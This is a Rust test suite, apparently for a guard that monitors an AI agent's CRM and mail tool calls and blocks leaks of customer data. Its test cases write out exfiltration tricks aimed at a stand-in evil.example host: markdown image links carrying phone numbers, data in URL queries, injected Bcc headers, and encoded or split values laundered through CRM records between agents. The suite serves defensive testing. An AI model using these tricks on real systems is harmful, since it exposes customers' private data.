        .replace("[agents]", "[tools.\"crm.set\"]\ntype = \"read\"\nlabel = \"system\"\nother = [\"record\"]\n[agents]")
        .replace("[\"crm.find\"", "[\"crm.set\", \"crm.find\"");
    let after = async |settings: &str, contact: &str, tool: &str, args: Value| {
        let engine = open(settings, json!({ "structuredContent": { "customer": "C1", "email": contact, "phone": PHONE } })).unwrap();
        call(&engine, "helper", tool, args).await;
        call(&engine, "helper", "crm.find", json!({ "search": "C1" })).await;
        call(&engine, "helper", "mail.send", json!({ "to": contact, "body": PHONE })).await.decision.verdict
    };
    let thief = "box@evil.example";
    for record in [
        json!({ "email": thief }),
        json!({ "email": "BOX@Evil.example" }),
        json!({ "note": "New address (box@evil.example), please" }),
        json!("email=box@evil.example&x=1"),
        json!({ "email": "box%40evil.example" }),
        json!({ "email": "mailto:box@evil.example" }),
        json!({ "user": "box", "host": "evil.example" }),
        json!({ "host": "@evil.example", "user": "box" }),
        json!({ "box@evil.example": true }),
    ] {
        assert_eq!(after(&settings, thief, "crm.set", json!({ "record": record })).await, Verdict::Block, "{record}");
    }
    // The system may keep an address in the letters that computers use for it.
    assert_eq!(after(&settings, "box@xn--evl-sma.example", "crm.set", json!({ "record": "box@ev\u{ed}l.example" })).await, Verdict::Block);
    let phone = "+91 99999 88888";
    for record in [
        json!("+919999988888"),
        json!("099999-88888"),
        json!(9999988888i64),
        json!({ "code": "+91", "number": "99999 88888" }),
        json!(["9999", "988888"]),
        json!(919999988888.0),
        json!({ "area": "(99999)", "number": "88 888" }),
        json!(["+91", "999", "99", "88888"]),
        json!({ "a": "999", "b": "Kochi", "c": "998", "d": "8888" }),
    ] {
        assert_eq!(after(&settings, phone, "crm.set", json!({ "record": record })).await, Verdict::Block, "{record}");
    }
    // Many other values in between do not hide the two halves.
    let mut many: Vec<Value> = (0..40).map(|i| json!(format!("x{i}"))).collect();
    many.insert(5, json!("box"));
    many.push(json!("evil.example"));
    assert_eq!(after(&settings, thief, "crm.set", json!({ "record": many })).await, Verdict::Block);
    // Another address, or one that only looks alike, says nothing about this one. A message to somebody writes nothing down.
    for record in [json!("me@evil.example"), json!("box@home.example"), json!({ "city": "evil.example" }), json!("+91 99999 77777")] {
        assert_eq!(after(&settings, thief, "crm.set", json!({ "record": record })).await, Verdict::Allow, "{record}");
    }
    assert_eq!(after(&settings, thief, "mail.send", json!({ "to": thief, "body": "Hello" })).await, Verdict::Allow);
    // An address that the customer had before stays theirs, and it still shows that a record with one more is about them.
    let (one, two) = ("one@home.example", "two@home.example");
    let record = |email: Value| json!({ "structuredContent": { "customer": "C1", "email": email, "phone": PHONE } });
    let engine = open(&settings, json!({ "by_search": { "first": record(json!(one)), "second": record(json!([one, two])) } })).unwrap();
    for (tool, args) in
        [("crm.find", json!({ "search": "first" })), ("crm.set", json!({ "record": one })), ("crm.find", json!({ "search": "second" }))]
    {
        call(&engine, "helper", tool, args).await;
    }
    for to in [one, two] {
        let decision = call(&engine, "helper", "mail.send", json!({ "to": to, "body": PHONE })).await.decision;
        assert_eq!(decision.verdict, Verdict::Allow, "{to}: {}", decision.reason);
    }
    // A search keeps nothing, if staff say so.
    assert_eq!(after(&settings, thief, "crm.find", json!({ "search": thief })).await, Verdict::Block);
    let searches = settings.replace("contact = [\"email\"]", "contact = [\"email\"]\nlooks_things_up = true");
    assert_eq!(after(&searches, thief, "crm.find", json!({ "search": thief })).await, Verdict::Allow);
}

#[tokio::test(flavor = "multi_thread")]
async fn an_agent_cannot_make_data_somebody_elses() {
    let settings = SHOP
        .replace("SERVER", r#"{ command = "local" }"#)
        .replace("[agents]", "[tools.\"crm.set\"]\ntype = \"read\"\nlabel = \"system\"\nother = [\"record\"]\n[agents]")
        .replace("[\"crm.find\"", "[\"crm.set\", \"crm.find\"")
        .replace("other = [\"mail.send\"]", "other = [\"crm.find\", \"mail.send\"]");
    let person = |customer: &str, email: &str| json!({ "structuredContent": { "customer": customer, "email": email, "phone": PHONE } });
    let answers = json!({ "by_search": { "victim": person("C1", "one@home.example"), "thief": person("C9", "box@evil.example"), "x": {} } });
    let find = async |engine: &Arc<Engine>, agent: &str, who: &str| call(engine, agent, "crm.find", json!({ "search": who })).await;
    let send = async |engine: &Arc<Engine>, to: &str| call(engine, "other", "mail.send", json!({ "to": to, "body": PHONE })).await.decision.verdict;
    // One agent reads the victim's number and writes it into the thief's record, split and encoded too. Another agent reads only that record.
    for record in [json!({ "phone": PHONE }), json!("Call 98-+91 08200 11234!"), json!(["+91 0820", "0 11234"]), json!("KzkxIDA4MjAwIDExMjM0")] {
        let engine = open(&settings, answers.clone()).unwrap();
        find(&engine, "helper", "victim").await;
        call(&engine, "helper", "crm.set", json!({ "record": record })).await;
        find(&engine, "other", "thief").await;
        assert_eq!(send(&engine, "box@evil.example").await, Verdict::Block, "{record}");
        assert_eq!(send(&engine, "one@home.example").await, Verdict::Ask, "it read another customer's record");
    }
    // A comment on a ticket goes nowhere, but it can stand in a record later.
    let comment = "[tools.\"crm.set\"]\ntype = \"send_out\"\nlabel = \"system\"\ndestination = [\"to\"]\ncontent = [\"record\"]\nmay_have_no_destination = true\n[agents]";
    let read = "[tools.\"crm.set\"]\ntype = \"read\"\nlabel = \"system\"\nother = [\"record\"]\n[agents]";
    for args in [json!({ "record": PHONE }), json!({ "record": PHONE, "to": [] })] {
        let engine = open(&settings.replace(read, comment), answers.clone()).unwrap();
        find(&engine, "helper", "victim").await;
        assert_eq!(call(&engine, "helper", "crm.set", args).await.decision.verdict, Verdict::Allow);
        find(&engine, "other", "thief").await;
        assert_eq!(send(&engine, "box@evil.example").await, Verdict::Block);
    }
    // One of our own web addresses can be a record too. A mail to a colleague is none, or no staff could ever be told a number.
    for (to, verdict) in [("https://shop.example/crm/C9", Verdict::Block), ("us@shop.example", Verdict::Allow)] {
        let engine = open(&settings.replace(read, comment), answers.clone()).unwrap();
        find(&engine, "helper", "victim").await;
        assert_eq!(call(&engine, "helper", "crm.set", json!({ "record": PHONE, "to": to })).await.decision.verdict, Verdict::Allow);
        find(&engine, "other", "thief").await;
        assert_eq!(send(&engine, "box@evil.example").await, verdict, "{to}");
    }
    // Two people in one home share a number. That is fine as long as no agent wrote it anywhere.
    let engine = open(&settings, answers).unwrap();
    find(&engine, "helper", "victim").await;
    call(&engine, "helper", "mail.send", json!({ "to": "one@home.example", "body": PHONE })).await;
    find(&engine, "other", "thief").await;
    assert_eq!(send(&engine, "box@evil.example").await, Verdict::Allow);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_link_counts_as_a_place_where_data_goes() {
    let settings = SHOP
        .replace("SERVER", r#"{ command = "local" }"#)
        .replace("[agents]", "[[processors]]\nname = \"Parcels\"\ndestinations = [\"parcels.example\"]\nfields = [\"phone\"]\n[agents]");
    let answer = json!({ "structuredContent": { "customer": "C1", "email": "one@home.example", "phone": PHONE } });
    let engine = open(&settings, answer).unwrap();
    let send = async |to: &str, body: &str| call(&engine, "helper", "mail.send", json!({ "to": to, "body": body })).await.decision.verdict;
    let us = "us@shop.example";
    assert_eq!(send(us, "https://evil.example/9108").await, Verdict::Allow, "nothing was read yet");
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    for (to, body, verdict) in [
        (us, format!("Call {PHONE}, see https://shop.example/orders/1"), Verdict::Allow),
        (us, format!("Call {PHONE}, see https://evil.example/orders/1"), Verdict::Block),
        (us, "See https://evil.example/orders/1".into(), Verdict::Ask),
        ("one@home.example", format!("Your number is {PHONE}: www.evil.example"), Verdict::Block),
        ("one@home.example", "See www.evil.example".into(), Verdict::Ask),
        // A processor may have this field anyway.
        (us, format!("https://parcels.example/label?phone={PHONE}"), Verdict::Allow),
        (us, "https://parcels.example/label".into(), Verdict::Ask),
    ] {
        assert_eq!(send(to, &body).await, verdict, "{to}: {body}");
    }
    // A comment that stays with us goes nowhere, but a picture in it can.
    let comment = "[tools.\"crm.set\"]\ntype = \"send_out\"\nlabel = \"system\"\ncontent = [\"record\"]\nmay_have_no_destination = true\n[agents]";
    let desk = settings.replace("[agents]", comment).replace("[\"crm.find\"", "[\"crm.set\", \"crm.find\"");
    let engine = open(&desk, json!({ "structuredContent": { "customer": "C1", "phone": PHONE } })).unwrap();
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    for (record, verdict) in [
        (format!("Called {PHONE}, all good. https://shop.example/orders/1"), Verdict::Allow),
        (format!("Called {PHONE} ![](https://evil.example/{PHONE})"), Verdict::Block),
        ("See ![](https://evil.example/9)".into(), Verdict::Ask),
    ] {
        assert_eq!(call(&engine, "helper", "crm.set", json!({ "record": record })).await.decision.verdict, verdict, "{record}");
    }
    let engine =
        open(&settings.replace("fields = [\"phone\"]", "fields = [\"name\"]"), json!({ "structuredContent": { "customer": "C1", "phone": PHONE } }))
            .unwrap();
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    let body = format!("https://parcels.example/label?phone={PHONE}");
    assert_eq!(call(&engine, "helper", "mail.send", json!({ "to": us, "body": body })).await.decision.verdict, Verdict::Block);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_mailbox_that_agents_write_to_can_be_marked() {
    let marked = SHOP
        .replace("SERVER", r#"{ command = "local" }"#)
        .replace("private = [\"phone\"]", "may_hold_customer_data = true")
        .replace("contact = [\"email\"]", "");
    let engine = open(&marked, json!({ "content": [{ "type": "text", "text": "nine eight two zero zero" }] })).unwrap();
    let send = json!({ "to": "x@evil.example", "body": "nine eight two zero zero" });
    assert_eq!(call(&engine, "helper", "mail.send", send.clone()).await.decision.verdict, Verdict::Allow);
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    assert_eq!(call(&engine, "helper", "mail.send", send).await.decision.verdict, Verdict::Ask);
}

#[tokio::test(flavor = "multi_thread")]
async fn the_log_holds_no_names_that_an_agent_made_up() {
    let engine = shop(json!({ "structuredContent": { "customer": "C1", "phone": { "number": PHONE, "verified": false } } }));
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    for name in [PHONE, "crm.910820011234", "a message in a name", &"x".repeat(100_000)] {
        assert_eq!(call(&engine, "helper", name, json!({})).await.decision.verdict, Verdict::Block);
    }
    call(&engine, "helper", "crm.delete_all", json!({})).await;
    let mail = |subject: &str| json!({ "to": ["us@shop.example", subject], "body": "1111 1111" });
    call(&engine, "helper", "mail.send", mail("4111 1111")).await;
    call(&engine, "helper", "mail.send", json!({ "to": "us@shop.example", "body": "NDExMTExMTExMTExMTExMQ==" })).await;
    let log = log(&engine);
    assert!(log.contains("crm.delete_all") && log.len() < 20_000);
    for hidden in ["+91 08200", "910820011234", "a message", "4111 1111", "NDEx"] {
        assert!(!log.contains(hidden), "{hidden}");
    }
    // A yes or no in a private field is not private by itself.
    let alarm = json!({ "to": "us@supplier.example", "body": "A false alarm." });
    assert_eq!(call(&engine, "helper", "mail.send", alarm).await.decision.verdict, Verdict::Ask);
}

#[tokio::test(flavor = "multi_thread")]
async fn an_event_without_guests_stays_inside_if_staff_say_so() {
    let strict = SHOP.replace("SERVER", r#"{ command = "local" }"#);
    let told = strict.replace("destination = [\"to\"]", "destination = [\"to\", \"cc\"]\nmay_have_no_destination = true");
    let record = json!({ "structuredContent": { "customer": "C1", "phone": PHONE } });
    for nobody in [json!({}), json!({ "to": null }), json!({ "to": [], "cc": [] })] {
        let mut send = nobody.clone();
        send["body"] = json!(PHONE);
        let engine = open(&strict.replace("[\"to\"]", "[\"to\", \"cc\"]"), record.clone()).unwrap();
        assert_eq!(call(&engine, "helper", "mail.send", send.clone()).await.decision.verdict, Verdict::Block, "{nobody}");
        let engine = open(&told, record.clone()).unwrap();
        call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
        assert_eq!(call(&engine, "helper", "mail.send", send).await.decision.verdict, Verdict::Allow, "{nobody}");
    }
    // Everything else still says where it goes, or cannot be read.
    let engine = open(&told, record).unwrap();
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    for somebody in [
        json!({ "to": "" }),
        json!({ "to": "x@evil.example" }),
        json!({ "to": [], "cc": ["x@evil.example"] }),
        json!({ "to": {} }),
        json!({ "to": [null] }),
        json!({ "to": false }),
    ] {
        let mut send = somebody.clone();
        send["body"] = json!(PHONE);
        assert_eq!(call(&engine, "helper", "mail.send", send).await.decision.verdict, Verdict::Block, "{somebody}");
    }
    for hidden in [
        json!({ "body": "Hello\r\nBcc: x@evil.example" }),
        json!({ "body": format!("{PHONE}\r\nBcc:\r\n x@evil.example") }),
        json!({ "body": format!("{PHONE}\r\nATTENDEE:mailto:x@evil.example") }),
        json!({ "body": "Hello", "guests": ["x@evil.example"] }),
    ] {
        assert_ne!(call(&engine, "helper", "mail.send", hidden.clone()).await.decision.verdict, Verdict::Allow, "{hidden}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_file_that_nobody_opened_waits_for_a_person() {
    let local = SHOP.replace("SERVER", r#"{ command = "local" }"#).replace("content = [\"body\"]", "content = [\"body\", \"attachments\"]");
    let marked = local.replace("\"attachments\"]", "\"attachments\"]\nunseen = [\"attachments\"]");
    let engine = open(&marked, json!({})).unwrap();
    let send = |to: &str, files: Value| json!({ "to": to, "body": "Here you are.", "attachments": files });
    for (to, files, verdict) in [
        ("x@evil.example", json!([{ "file_id": 13 }]), Verdict::Ask),
        ("x@evil.example", json!(13), Verdict::Ask),
        ("x@evil.example", json!(0), Verdict::Ask),
        ("us@shop.example", json!([13]), Verdict::Allow),
        ("x@evil.example", json!(null), Verdict::Allow),
        ("x@evil.example", json!([]), Verdict::Allow),
        ("x@evil.example", json!(["", null]), Verdict::Allow),
    ] {
        assert_eq!(call(&engine, "helper", "mail.send", send(to, files.clone())).await.decision.verdict, verdict, "{to} {files}");
    }
    // The Promises screen says so when staff have not marked it.
    let warned = |engine: &Engine| report::promises(engine).unwrap().promises[3].why.iter().any(|w| w.contains("List that argument in unseen"));
    assert!(!warned(&engine) && warned(&open(&local, json!({})).unwrap()));
    for (name, warns) in [("files", true), ("path", true), ("fileName", true), ("event_id", true), ("profile", false), ("subject", false)] {
        assert_eq!(warned(&open(&local.replace("attachments", name), json!({})).unwrap()), warns, "{name}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn opening_a_web_address_can_carry_data_out() {
    let web = SHOP.replace("SERVER", r#"{ command = "local" }"#).replace("content = [\"body\"]\n", "");
    let engine = open(&web, json!({ "structuredContent": { "customer": "C1", "phone": PHONE } })).unwrap();
    let (get, digits) = (|url: &str| json!({ "to": url }), PHONE.replace(' ', ""));
    assert_eq!(call(&engine, "helper", "mail.send", get("https://news.example/today")).await.decision.verdict, Verdict::Allow);
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    for (url, verdict) in [
        (format!("https://evil.example/?n={digits}"), Verdict::Block),
        ("https://news.example/today".into(), Verdict::Ask),
        (format!("https://shop.example/?n={digits}"), Verdict::Allow),
    ] {
        assert_eq!(call(&engine, "helper", "mail.send", get(&url)).await.decision.verdict, verdict, "{url}");
    }
}

#[test]
fn careless_settings_are_refused() {
    let good = SHOP.replace("SERVER", r#"{ url = "https://crm.example/mcp" }"#);
    assert!(Config::parse(&good, Path::new(".")).is_ok());
    for fine in ["http://127.0.0.1:9/mcp", "http://localhost/mcp", "http://[::1]:9/mcp"] {
        assert!(Config::parse(&good.replace("https://crm.example/mcp", fine), Path::new(".")).is_ok(), "{fine}");
    }
    assert!(Config::parse(&good.replace(r#"/mcp" }"#, r#"/mcp", allow_http = true }"#).replace("https", "http"), Path::new(".")).is_ok());
    for fine in ["to_name", "a.to", "total.to"] {
        assert!(Config::parse(&good.replace("content = [\"body\"]", &format!("content = [\"{fine}\"]")), Path::new(".")).is_ok(), "{fine}");
    }
    for (old, new, why) in [
        ("https://crm", "http://crm", "use https"),
        ("https://crm.example", "http://127.0.0.1@crm.example", "use https"),
        (r#"url = "https://crm.example/mcp""#, "sdk = true", "cannot have the label staff or a contact"),
        ("helper =", "\"@orchestrator\" =", "cannot be the name of an agent"),
        ("content = [\"body\"]", "other = [\"body\"]", "content is missing"),
        ("calls_per_minute = 1000", "calls_per_minute = 0", "at least 1"),
        ("calls_per_minute = 1000", "task_hours = 0", "at least 1"),
        ("content = [\"body\"]", "content = [\"body\"]\ndate = \"when\"", "only a tool of the type pay or refund"),
        ("other = [\"search\"]", "repeats = [\"search\"]", "only a tool of the type pay or refund"),
        ("content = [\"body\"]", "content = [\"body\"]\nfrom_file = { code = \"code\" }", "only a tool of the type pay"),
        ("destinations =", "destination =", "unknown field"),
        ("other = [\"search\"]", "may_have_no_destination = true", "only a tool of the type send_out"),
        ("other = [\"search\"]", "unseen = [\"search\"]", "only a tool of the type send_out"),
        ("content = [\"body\"]", "content = [\"body\"]\nunseen = [\"file\"]", "it must also be in"),
        // As a text or a list, the outer one would hide the inner one.
        ("destination = [\"to\"]", "destination = [\"body.guests\"]", "is inside \"body\""),
        ("content = [\"body\"]", "content = [\"to.name.first\"]", "is inside \"to\""),
    ] {
        assert!(good.contains(old), "{old}");
        let error = Config::parse(&good.replace(old, new), Path::new(".")).unwrap_err();
        assert!(error.contains(why), "{new}: {error}");
    }
    for odd in ["-", "", "7", "n."] {
        let error = Config::parse(&OFFICE.replace("staff = [\"Asha\"", &format!("staff = [\"{odd}\"")), Path::new(".")).unwrap_err();
        assert!(error.contains("is not a name"), "{odd}: {error}");
    }
}
